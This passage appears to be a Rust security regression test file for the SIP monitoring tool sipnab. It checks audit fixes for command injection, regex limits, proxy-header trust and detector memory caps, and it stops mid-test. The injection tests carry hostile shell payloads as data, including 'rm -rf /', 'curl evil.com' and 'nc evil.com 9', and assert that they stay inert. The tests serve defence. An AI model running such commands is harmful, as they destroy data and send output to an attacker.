// SPDX-License-Identifier: MIT OR Apache-2.0
// SPDX-FileCopyrightText: The sipnab contributors

//! Security regression tests for the sipnab security audit.
//!
//! Each test validates that a specific audit finding is fixed and cannot
//! regress. Tests are organized by audit finding ID (C1, H1, M2, etc.).
#![cfg(feature = "native")]

use std::net::{IpAddr, Ipv4Addr};

use chrono::{DateTime, Utc};

use sipnab::capture::parse::TransportProto;
use sipnab::output::event_exec::EventExecEngine;
use sipnab::output::fail2ban;
use sipnab::output::prometheus::{PrometheusMetrics, format_metrics};
use sipnab::security::alerting::{AlertEngine, AlertRule, sanitize_log_value};
use sipnab::security::{FraudDetector, RegFloodDetector, ScannerDetector};

type TestError = Box<dyn std::error::Error>;

// ── Helpers ─────────────────────────────────────────────────────────

/// Loopback IPv4 address used as the default packet endpoint.
/// A fixed capture time. The alert engine measures cooldowns and windows
/// in packet time, so a test that wants "an immediate repeat" passes the
/// same stamp twice rather than racing a wall clock.
fn at_t() -> Result<chrono::DateTime<chrono::Utc>, TestError> {
    Ok(chrono::DateTime::from_timestamp(1_700_000_000, 0).ok_or("valid timestamp")?)
}

fn localhost() -> IpAddr {
    IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1))
}

/// Fixed deterministic timestamp (2024-06-15 14:00:00 UTC) for parses.
fn ts() -> Result<DateTime<Utc>, TestError> {
    Ok(
        chrono::TimeZone::with_ymd_and_hms(&Utc, 2024, 6, 15, 14, 0, 0)
            .single()
            .ok_or("valid timestamp")?,
    )
}

/// Assembles a raw SIP message from a first line, header lines, and a body,
/// with CRLF line endings and the blank separator line.
///
/// # Arguments
/// * `first_line` — request or status line without line ending.
/// * `headers` — header lines without line endings.
/// * `body` — message body bytes (may be empty).
fn build_sip(first_line: &str, headers: &[&str], body: &[u8]) -> Vec<u8> {
    let mut msg = Vec::new();
    msg.extend_from_slice(first_line.as_bytes());
    msg.extend_from_slice(b"\r\n");
    for h in headers {
        msg.extend_from_slice(h.as_bytes());
        msg.extend_from_slice(b"\r\n");
    }
    msg.extend_from_slice(b"\r\n");
    msg.extend_from_slice(body);
    msg
}

// =====================================================================
// C1+C2: Command Injection Prevention
// =====================================================================

/// Poll `cond` every 10ms until it returns Some or `deadline` expires.
/// Replaces fixed sleeps: returns as soon as the condition holds (fast on
/// fast machines) while tolerating slow CI runners (generous deadline).
fn wait_until<T>(deadline: std::time::Duration, mut cond: impl FnMut() -> Option<T>) -> Option<T> {
    let start = std::time::Instant::now();
    loop {
        if let Some(v) = cond() {
            return Some(v);
        }
        if start.elapsed() > deadline {
            return None;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
}

/// Wait for a spawned event-exec child to write non-empty file content.
fn wait_for_file(path: &str) -> Result<String, TestError> {
    Ok(wait_until(
        std::time::Duration::from_secs(10),
        || match std::fs::read_to_string(path) {
            Ok(s) if !s.is_empty() => Some(s),
            _ => None,
        },
    )
    .ok_or("event-exec child should write the file within 10s")?)
}

/// A minimal [`tracing::Subscriber`] that records each event's level and
/// rendered message so a test can assert a specific warning fired. Only the
/// `tracing` facade (a direct dependency) is used — the test crate has no
/// `tracing-subscriber` dependency to install a capturing layer with.
#[derive(Clone, Default)]
struct WarnCapture {
    events: std::sync::Arc<std::sync::Mutex<Vec<(tracing::Level, String)>>>,
}

impl tracing::Subscriber for WarnCapture {
    fn enabled(&self, _md: &tracing::Metadata<'_>) -> bool {
        true
    }
    fn new_span(&self, _span: &tracing::span::Attributes<'_>) -> tracing::span::Id {
        tracing::span::Id::from_u64(1)
    }
    fn record(&self, _span: &tracing::span::Id, _values: &tracing::span::Record<'_>) {}
    fn record_follows_from(&self, _span: &tracing::span::Id, _follows: &tracing::span::Id) {}
    fn event(&self, event: &tracing::Event<'_>) {
        struct MsgVisitor(String);
        impl tracing::field::Visit for MsgVisitor {
            fn record_debug(&mut self, field: &tracing::field::Field, value: &dyn std::fmt::Debug) {
                if field.name() == "message" {
                    use std::fmt::Write as _;
                    let _ = write!(self.0, "{value:?}");
                }
            }
        }
        let mut visitor = MsgVisitor(String::new());
        event.record(&mut visitor);
        // A poisoned lock still holds every event recorded before the
        // panic that poisoned it; keep recording rather than lose them.
        self.events
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .push((*event.metadata().level(), visitor.0));
    }
    fn enter(&self, _span: &tracing::span::Id) {}
    fn exit(&self, _span: &tracing::span::Id) {}
}

/// C1/C2: Verify that command injection via SIP Call-ID is not possible.
/// Attacker crafts Call-ID with `$(id)` shell metacharacter -- the spawned
/// command receives the value via env var, not interpolated into the shell
/// command string. We verify by spawning a command that writes the env var
/// to a temp file and checking that the literal malicious string is there
/// (it was passed as data, not executed).
#[test]
fn exec_template_no_command_injection_via_call_id() -> Result<(), TestError> {
    let malicious_call_id = "$(id)@evil.com";

    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            &format!("Call-ID: {malicious_call_id}"),
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    // The SIP message holds the malicious value as-is
    assert_eq!(msg.call_id(), Some(malicious_call_id));

    // Spawn a command that writes SIPNAB_CALL_ID env var to a temp file.
    // If the value were interpolated into the shell command, $(id) would
    // execute. By passing via env var, the literal string is preserved.
    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_CALL_ID\" > {tmp_path}");

    let mut engine = EventExecEngine::new(
        Some(cmd),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;
    engine.fire_dialog_event(&dialog);

    let contents = wait_for_file(&tmp_path)?;
    assert_eq!(
        contents, malicious_call_id,
        "env var should contain the literal malicious string, not its shell expansion"
    );
    Ok(())
}

/// C1/C2: From header with shell command substitution must not be
/// interpolated into the command string.
#[test]
fn exec_template_no_injection_via_from_header() -> Result<(), TestError> {
    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:$(rm -rf /)@evil.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: safe@test",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    // The From header retains the malicious value
    let from = msg.from_header().ok_or("msg.from_header() returned None")?;
    assert!(
        from.contains("$(rm -rf /)"),
        "From header should preserve original value"
    );

    // Spawn a command that writes SIPNAB_FROM to a temp file
    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_FROM\" > {tmp_path}");

    let mut engine = EventExecEngine::new(
        Some(cmd),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;
    engine.fire_dialog_event(&dialog);

    // SIPNAB_FROM contains the user part extracted from the From URI, not
    // the full header. The key point: the shell did not execute $(rm -rf /).
    // If it had, the file would be missing or contain different content.
    let contents = wait_for_file(&tmp_path)?;
    assert!(
        !contents.is_empty(),
        "command should have written env var content"
    );
    Ok(())
}

/// C1/C2: Backtick-based command injection in Call-ID must not execute.
#[test]
fn exec_template_no_injection_via_backticks() -> Result<(), TestError> {
    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: `whoami`@evil.com",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_CALL_ID\" > {tmp_path}");

    let mut engine = EventExecEngine::new(
        Some(cmd),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;
    engine.fire_dialog_event(&dialog);

    let contents = wait_for_file(&tmp_path)?;
    assert_eq!(
        contents, "`whoami`@evil.com",
        "backticks must be preserved literally, not executed"
    );
    Ok(())
}

/// C1/C2: Semicolon in Call-ID must not allow command chaining.
#[test]
fn exec_template_no_injection_via_semicolon() -> Result<(), TestError> {
    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: innocent; rm -rf /",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_CALL_ID\" > {tmp_path}");

    let mut engine = EventExecEngine::new(
        Some(cmd),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;
    engine.fire_dialog_event(&dialog);

    let contents = wait_for_file(&tmp_path)?;
    assert_eq!(
        contents, "innocent; rm -rf /",
        "semicolons must be preserved literally, not interpreted by shell"
    );
    Ok(())
}

/// C1/C2: Pipe character in Call-ID must not allow command piping.
#[test]
fn exec_template_no_injection_via_pipe() -> Result<(), TestError> {
    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: innocent | curl evil.com",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_CALL_ID\" > {tmp_path}");

    let mut engine = EventExecEngine::new(
        Some(cmd),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;
    engine.fire_dialog_event(&dialog);

    let contents = wait_for_file(&tmp_path)?;
    assert_eq!(
        contents, "innocent | curl evil.com",
        "pipe characters must be preserved literally, not interpreted by shell"
    );
    Ok(())
}

/// C1/C2: Alert exec detail with shell metacharacters must be passed as an
/// env var, not interpolated. We actually fire the alert with a payload full
/// of shell metacharacters and confirm the spawned command received it as
/// inert data: the value lands in the temp file verbatim. Had the detail been
/// interpolated into the command string, `$(id)` / backticks / `rm -rf /`
/// would have executed and the file contents would differ.
#[test]
fn alert_exec_no_injection_via_detail() -> Result<(), TestError> {
    // The exec command echoes $SIPNAB_DETAIL (the only channel for the detail)
    // into a temp file.
    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_DETAIL\" > {tmp_path}");

    let mut engine = AlertEngine::new(vec![AlertRule::parse("test:1/1s")?], Some(cmd));

    // Shell metacharacters that would execute if the detail were spliced into
    // the command string. No CR/LF, so log-sanitization leaves it byte-exact.
    let malicious = "$(id); rm -rf / `whoami` | nc evil.com 9";
    let fired = engine.fire("test", localhost(), malicious, at_t()?);
    assert!(
        fired,
        "alert should fire (fresh (src, type), not in cooldown)"
    );

    let contents = wait_for_file(&tmp_path)?;
    assert_eq!(
        contents, malicious,
        "SIPNAB_DETAIL must hold the literal payload, not its shell expansion"
    );
    Ok(())
}

/// C1/C2: Legacy %variable placeholders are migrated to $SIPNAB_* env
/// var references at construction time. We verify by spawning a command
/// with legacy syntax and checking that the env vars are set.
#[test]
fn template_migration_converts_percent_to_env_vars() -> Result<(), TestError> {
    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: migration-test@example.com",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    // Use legacy %call_id syntax -- it should be migrated to $SIPNAB_CALL_ID
    let tmp = tempfile::NamedTempFile::new()?;
    let tmp_path = tmp
        .path()
        .to_str()
        .ok_or("tmp.path() is not UTF-8")?
        .to_string();
    let cmd = format!("printf '%s' \"$SIPNAB_CALL_ID\" > {tmp_path}");

    // Pass the template with legacy %call_id -- the engine migrates it
    let legacy_cmd = cmd.replace("$SIPNAB_CALL_ID", "%call_id");
    let mut engine = EventExecEngine::new(
        Some(legacy_cmd),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;
    engine.fire_dialog_event(&dialog);

    let contents = wait_for_file(&tmp_path)?;
    assert_eq!(
        contents, "migration-test@example.com",
        "%call_id should have been migrated to $SIPNAB_CALL_ID and resolved via env var"
    );
    Ok(())
}

// =====================================================================
// H1: Regex Size Limit on Scanner Patterns
// =====================================================================

/// H1: Scanner detector rejects oversized regex patterns. A massive regex
/// must be silently skipped, not compiled.
///
/// The limit caps compile-time and memory cost, not ReDoS: the `regex` crate
/// is linear-time and does not backtrack.
#[test]
fn scanner_detect_rejects_oversized_regex() -> Result<(), TestError> {
    // Build a regex pattern that exceeds the 1MB size limit.
    // Nested quantifiers like (a+)+ are exponential after compilation.
    let huge_pattern = "a".repeat(500_000);
    let detector = ScannerDetector::new(std::slice::from_ref(&huge_pattern));

    // The built-in patterns should still be present, but the oversized
    // one should have been skipped. We verify by checking that a known
    // scanner UA is still detected (built-in patterns compiled fine).
    let raw = build_sip(
        "OPTIONS sip:target@example.com SIP/2.0",
        &[
            "From: <sip:scanner@example.com>;tag=s1",
            "To: <sip:target@example.com>",
            "Call-ID: regex-test@example.com",
            "CSeq: 1 OPTIONS",
            "User-Agent: friendly-scanner",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        IpAddr::V4(Ipv4Addr::new(10, 0, 0, 99)),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;

    let mut det = detector;
    assert!(
        det.check(&msg).is_some(),
        "built-in patterns should still work after oversized pattern is rejected"
    );
    Ok(())
}

/// H1: Invalid regex patterns must not panic -- they are silently skipped.
#[test]
fn scanner_detect_handles_invalid_regex_gracefully() -> Result<(), TestError> {
    // Unclosed group, invalid regex syntax
    let invalid_patterns = vec![
        "(?P<unclosed".to_string(),
        "[invalid".to_string(),
        "***".to_string(),
    ];
    // Should not panic during construction
    let _detector = ScannerDetector::new(&invalid_patterns);
    Ok(())
}

// =====================================================================
// H2: X-Forwarded-For Not Trusted
// =====================================================================

/// H2: The API rate limiter must use the actual connection IP, not a
/// forged X-Forwarded-For header. The extract_client_ip function ignores
/// proxy headers entirely.
#[cfg(feature = "api")]
#[test]
fn api_ignores_x_forwarded_for_header() -> Result<(), TestError> {
    use sipnab::output::api::RateLimiter;

    // The RateLimiter uses IpAddr directly (from ConnectInfo, not headers).
    // Verify that the rate limiter tracks by the provided IP, regardless
    // of what any header says.
    let mut limiter = RateLimiter::new(5, 1024);
    let real_ip = IpAddr::V4(Ipv4Addr::new(192, 168, 1, 100));

    // 5 requests from the real IP should exhaust the limit
    for _ in 0..5 {
        assert!(limiter.check(real_ip));
    }
    // 6th request from same IP should be denied
    assert!(
        !limiter.check(real_ip),
        "rate limiter must track by actual IP, not X-Forwarded-For"
    );

    // A different IP should still be allowed
    let other_ip = IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1));
    assert!(
        limiter.check(other_ip),
        "different IP should be independent"
    );
    Ok(())
}

// =====================================================================
// H4: Security Detector HashMap Caps
// =====================================================================

/// The H4 entry cap shared by every security detector and the alert engine.
const H4_CAP: u32 = 10_000;

/// IP used for the "victim" whose accumulated state we track across a flood.
/// Far above the flood's IP range (`1..=H4_CAP + 1`) so it never collides.
fn victim_ip() -> IpAddr {
    IpAddr::V4(Ipv4Addr::from(u32::MAX))
}

/// One probe transaction `n` from `src`, and the `403` that refuses it.
///
/// Scaffolding for [`scanner_detector_caps_behavioral_entries`], whose subject
/// is the H4 entry cap rather than the signature. All it has to do is
/// accumulate per-source state the cap can then be seen to evict — but it can
/// only do that by satisfying whatever arms the detector, so it is worth being
/// explicit about what that now is.
///
/// A rate alone arms nothing. The behavioral signature reports a source once
/// the capture shows an OUTCOME: its probes refused, or going unanswered. This
/// pair takes the refusal route, which needs no clock — every message here
/// carries the same timestamp, so no window expires and no probe ever ages
/// past the answer grace, leaving the refusals as the only thing in play and
/// the arming exactly countable.
///
/// Two details are load-bearing, and both were missing from the single reused
/// message this replaced:
///
/// * the top `Via` **branch** is unique per probe, because that is the
///   transaction identifier. Repeat one — or omit it, as the old fixture did —
///   and the detector cannot tie the refusal back to the probe it answers.
/// * the refusal **echoes that branch**, which is what makes it evidence about
///   this probe rather than an unrelated response to the same peer.
///
/// `403` rather than `401`: an auth challenge is what every registration
/// begins with, so it carries no reconnaissance signal and is not counted.
fn refused_probe(
    n: u32,
    src: IpAddr,
) -> Result<(sipnab::sip::SipMessage, sipnab::sip::SipMessage), TestError> {
    let via = format!("Via: SIP/2.0/UDP scanner.example.com;branch=z9hG4bK-cap-{n}");
    let call_id = format!("Call-ID: cap-{n}@test");
    let cseq = format!("CSeq: {n} OPTIONS");
    let parse = |raw: &[u8], from: IpAddr, to: IpAddr| -> Result<_, TestError> {
        Ok(sipnab::sip::parse_sip(
            raw,
            ts()?,
            from,
            to,
            5060,
            5060,
            TransportProto::Udp,
        )?)
    };
    let probe = parse(
        &build_sip(
            "OPTIONS sip:target@example.com SIP/2.0",
            &[
                &via,
                "From: <sip:scanner@example.com>;tag=s1",
                "To: <sip:target@example.com>",
                &call_id,
                &cseq,
                "Content-Length: 0",
            ],
            b"",
        ),
        src,
        localhost(),
    )?;
    // A response travels back the way the request came, so its DESTINATION is
    // the source whose probe it settles.
    let refusal = parse(
        &build_sip(
            "SIP/2.0 403 Forbidden",
            &[
                &via,
                "From: <sip:scanner@example.com>;tag=s1",
                "To: <sip:target@example.com>;tag=t1",
                &call_id,
                &cseq,
                "Content-Length: 0",
            ],
            b"",
        ),
        localhost(),
        src,
    )?;
    Ok((probe, refusal))
}

/// The H4 caps are enforced by evicting the *oldest* entry once the map is
/// full. These tests prove that directly and deterministically, with no
/// dependence on allocator/RSS behavior:
///
/// 1. a *control* confirms one-more-probe from a tracked source alerts — so
///    the detector's accumulation is real and the negative assertion has teeth;
/// 2. the *victim* is seeded to one probe below its alert threshold, made the
///    oldest entry, then `H4_CAP + 1` fresh source IPs are fed — enough to fill
///    the map and evict the oldest (the victim);
/// 3. a final probe from the victim must NOT alert: a working cap evicted its
///    state (fresh count), whereas a regressed cap would have retained it and
///    the extra probe would cross the threshold and alert — failing the test.
///
/// H4: Scanner detector behavioral tracking must be capped to prevent memory
/// exhaustion from diverse source IPs. Rate alert fires when probe count
/// exceeds `BEHAVIORAL_THRESHOLD` (10) within the 5s window **and** the
/// capture shows the source being refused — see [`refused_probe`].
#[test]
#[serial_test::serial]
fn scanner_detector_caps_behavioral_entries() -> Result<(), TestError> {
    // Each call is one probe transaction and the refusal that answers it. The
    // alert under test belongs to the probe; the refusal never alerts.
    let mut seq = 0u32;
    let mut probe = |detector: &mut ScannerDetector, ip: IpAddr| -> Result<_, TestError> {
        seq += 1;
        let (probe, refusal) = refused_probe(seq, ip)?;
        let alert = detector.check(&probe);
        let _ = detector.check(&refusal);
        Ok(alert)
    };

    // Control: the 11th probe from a single source alerts (10 do not).
    let mut control = ScannerDetector::new(&[]);
    for _ in 0..10 {
        assert!(probe(&mut control, victim_ip())?.is_none());
    }
    assert!(
        probe(&mut control, victim_ip())?.is_some(),
        "control: an 11th probe must alert, else the eviction check is vacuous"
    );

    // Seed the victim to 10 probes (one below the alert threshold), oldest.
    let mut detector = ScannerDetector::new(&[]);
    for _ in 0..10 {
        assert!(probe(&mut detector, victim_ip())?.is_none());
    }
    // Fill the map with fresh IPs, evicting the oldest entry (the victim).
    for ip in 1..=H4_CAP + 1 {
        let _ = probe(&mut detector, IpAddr::V4(Ipv4Addr::from(ip)))?;
    }
    // The victim's next probe must start fresh — proof its state was evicted.
    assert!(
        probe(&mut detector, victim_ip())?.is_none(),
        "cap regressed: victim state survived the flood and re-alerted"
    );
    Ok(())
}

/// H4: Fraud detector call patterns must be capped. Uses the wangiri path: a
/// 3rd short call to the same numeric prefix alerts (`WANGIRI_THRESHOLD` = 3).
///
/// Each probe is a call that has ENDED: a `BYE` against a dialog whose span is
/// one second. A call's duration is only knowable once the call is over, so a
/// dialog still in `Trying` — which is all `SipDialog::new` produces — has no
/// duration that could be short. The earlier form of this test set
/// `updated_at` by hand on an unfinished dialog, which is exactly the state
/// that used to make every call in a capture look like a short one.
#[test]
#[serial_test::serial]
fn fraud_detector_caps_call_pattern_entries() -> Result<(), TestError> {
    let headers = [
        "From: <sip:attacker@example.com>;tag=f1",
        "To: <sip:5551234@example.com>;tag=t1",
        "Call-ID: fraud-cap@test",
        "CSeq: 1 INVITE",
        "Content-Length: 0",
    ];
    let parse = |raw: &[u8]| -> Result<_, TestError> {
        Ok(sipnab::sip::parse_sip(
            raw,
            ts()?,
            localhost(),
            localhost(),
            5060,
            5060,
            TransportProto::Udp,
        )?)
    };
    let invite = parse(&build_sip(
        "INVITE sip:5551234@example.com SIP/2.0",
        &headers,
        b"",
    ))?;
    let bye = parse(&build_sip(
        "BYE sip:5551234@example.com SIP/2.0",
        &headers,
        b"",
    ))?;

    let mut seq = 0usize;
    let mut probe = |detector: &mut FraudDetector, ip: IpAddr| -> Result<_, TestError> {
        seq += 1;
        let mut dialog = sipnab::sip::dialog::SipDialog::new(&invite).ok_or("dialog")?;
        dialog.src_addr = ip;
        dialog.call_id = format!("fraud-cap-{seq}@test");
        // The BYE ends the dialog; the span is then the call's duration.
        sipnab::sip::dialog::update_state(&mut dialog, &bye);
        dialog.updated_at = dialog.created_at + chrono::TimeDelta::seconds(1);
        dialog.latest_message_at = dialog.updated_at;
        Ok(detector.check(&bye, &dialog))
    };

    // Control: the 3rd short call to the same prefix alerts (2 do not).
    let mut control = FraudDetector::new(None);
    for _ in 0..2 {
        assert!(probe(&mut control, victim_ip())?.is_none());
    }
    assert!(
        probe(&mut control, victim_ip())?.is_some(),
        "control: a 3rd short call must alert, else the eviction check is vacuous"
    );

    // Seed the victim to 2 short calls (one below threshold), oldest.
    let mut detector = FraudDetector::new(None);
    for _ in 0..2 {
        assert!(probe(&mut detector, victim_ip())?.is_none());
    }
    for ip in 1..=H4_CAP + 1 {
        let _ = probe(&mut detector, IpAddr::V4(Ipv4Addr::from(ip)))?;
    }
    assert!(
        probe(&mut detector, victim_ip())?.is_none(),
        "cap regressed: victim call-pattern survived the flood and re-alerted"
    );
    Ok(())
}

/// One credentialed REGISTER from `src` on transaction `n`, and the 401 that
/// refuses it. The registration flood detector counts the pair as one
/// challenged failure for `src`; the REGISTER alone is never the evidence.
///
/// Each pair is stamped one microsecond after the last, so "the oldest
/// entry" is a fact about the capture rather than about HashMap iteration
/// order, and ten thousand of them still sit inside one one-second window.
fn refused_registration(
    n: u32,
    src: IpAddr,
) -> Result<(sipnab::sip::SipMessage, sipnab::sip::SipMessage), TestError> {
    let at = ts()? + chrono::TimeDelta::microseconds(i64::from(n));
    let via = format!("Via: SIP/2.0/UDP 10.9.0.1:5060;branch=z9hG4bK-reg-{n}");
    let call_id = format!("Call-ID: reg-{n}@test");
    let register = build_sip(
        "REGISTER sip:registrar@example.com SIP/2.0",
        &[
            via.as_str(),
            "From: <sip:user@example.com>;tag=r1",
            "To: <sip:user@example.com>",
            call_id.as_str(),
            "CSeq: 1 REGISTER",
            "Authorization: Digest username=\"user\", realm=\"example.com\", nonce=\"abc\", \
             uri=\"sip:example.com\", response=\"0000\"",
            "Content-Length: 0",
        ],
        b"",
    );
    let refusal = build_sip(
        "SIP/2.0 401 Unauthorized",
        &[
            via.as_str(),
            "From: <sip:user@example.com>;tag=r1",
            "To: <sip:user@example.com>;tag=r2",
            call_id.as_str(),
            "CSeq: 1 REGISTER",
            "Content-Length: 0",
        ],
        b"",
    );
    let parse = |raw: &[u8], s: IpAddr, d: IpAddr| -> Result<_, TestError> {
        Ok(sipnab::sip::parse_sip(
            raw,
            at,
            s,
            d,
            5060,
            5060,
            TransportProto::Udp,
        )?)
    };
    Ok((
        parse(&register, src, localhost())?,
        parse(&refusal, localhost(), src)?,
    ))
}

/// One challenged failure for `ip`: the REGISTER, which must never alert on
/// its own, then the refusal, whose verdict is returned.
fn challenged_failure(
    detector: &mut RegFloodDetector,
    seq: &mut u32,
    ip: IpAddr,
) -> Result<Option<sipnab::security::RegFloodAlert>, TestError> {
    *seq += 1;
    let (register, refusal) = refused_registration(*seq, ip)?;
    assert!(
        detector.check(&register).is_none(),
        "a REGISTER raised the alert on its own: a request is a volume, and only the \
         registrar's answer to it is an outcome"
    );
    Ok(detector.check(&refusal))
}

/// H4: Registration flood detector source tracking must be capped. The alert
/// fires when challenged FAILURES -- credentialed REGISTERs the registrar
/// refused -- exceed the threshold within the 1s window.
#[test]
#[serial_test::serial]
fn reg_flood_detector_caps_source_entries() -> Result<(), TestError> {
    let mut seq = 0u32;

    // Control: with threshold 5, the 6th challenged failure alerts (5 do not).
    let mut control = RegFloodDetector::new(5);
    for _ in 0..5 {
        assert!(challenged_failure(&mut control, &mut seq, victim_ip())?.is_none());
    }
    assert!(
        challenged_failure(&mut control, &mut seq, victim_ip())?.is_some(),
        "control: a 6th challenged failure must alert, else the eviction check is vacuous"
    );

    // Seed the victim to 5 failures (one below threshold), oldest.
    let mut detector = RegFloodDetector::new(5);
    for _ in 0..5 {
        assert!(challenged_failure(&mut detector, &mut seq, victim_ip())?.is_none());
    }
    for ip in 1..=H4_CAP + 1 {
        let _ = challenged_failure(&mut detector, &mut seq, IpAddr::V4(Ipv4Addr::from(ip)))?;
    }
    assert!(
        challenged_failure(&mut detector, &mut seq, victim_ip())?.is_none(),
        "cap regressed: victim source state survived the flood and re-alerted"
    );
    Ok(())
}

/// A flood of responses must not be able to evict a tracked source.
///
/// The cap is applied where entries are created, and a response never
/// creates one. The shipped code created an entry for every 401 aimed at a
/// destination this detector had never seen a REGISTER from -- uncapped, on
/// the branch the cap did not reach -- so ten thousand stray challenges made
/// the one real source the oldest entry, and the next REGISTER from anyone
/// evicted its state in the middle of the brute force it was counting.
#[test]
#[serial_test::serial]
fn reg_flood_response_flood_cannot_evict_a_tracked_source() -> Result<(), TestError> {
    let mut seq = 0u32;
    let mut detector = RegFloodDetector::new(5);
    for _ in 0..5 {
        assert!(challenged_failure(&mut detector, &mut seq, victim_ip())?.is_none());
    }
    // A 401 toward every address in a range, none of them answering a
    // REGISTER this detector saw.
    for ip in 1..=H4_CAP + 1 {
        seq += 1;
        let (_, refusal) = refused_registration(seq, IpAddr::V4(Ipv4Addr::from(ip)))?;
        assert!(detector.check(&refusal).is_none());
    }
    // One more source registers. If the responses created entries, the map
    // is at its cap and this evicts the oldest -- the victim.
    seq += 1;
    let (newcomer, _) = refused_registration(seq, IpAddr::V4(Ipv4Addr::new(10, 200, 0, 1)))?;
    let _ = detector.check(&newcomer);
    assert!(
        challenged_failure(&mut detector, &mut seq, victim_ip())?.is_some(),
        "the victim's five failures were lost: a flood of responses to addresses that \
         never registered filled the map and evicted the one source that did"
    );
    Ok(())
}

/// H4: Alert engine cooldown tracking must be capped. A fired (src, rule) pair
/// is suppressed until its cooldown expires; a long cooldown makes "does the
/// engine still remember this pair?" directly observable via `fire`'s return.
#[test]
#[serial_test::serial]
fn alert_engine_caps_cooldown_entries() -> Result<(), TestError> {
    // Hour-long cooldown so a remembered pair stays suppressed for the whole
    // test; the map key is (src_ip, rule).
    let new_engine = || -> Result<AlertEngine, TestError> {
        Ok(AlertEngine::new(
            vec![AlertRule::parse("test:1/1s:1h")?],
            None,
        ))
    };

    // Control: a repeat fire of the same pair is suppressed (cooldown works).
    let mut control = new_engine()?;
    assert!(
        control.fire("test", victim_ip(), "d", at_t()?),
        "first fire must fire"
    );
    assert!(
        !control.fire("test", victim_ip(), "d", at_t()?),
        "control: an immediate repeat must be suppressed, else the check is vacuous"
    );

    // Seed the victim's cooldown entry (oldest), then flood fresh source IPs to
    // fill the map and evict the oldest (the victim).
    let mut engine = new_engine()?;
    assert!(
        engine.fire("test", victim_ip(), "d", at_t()?),
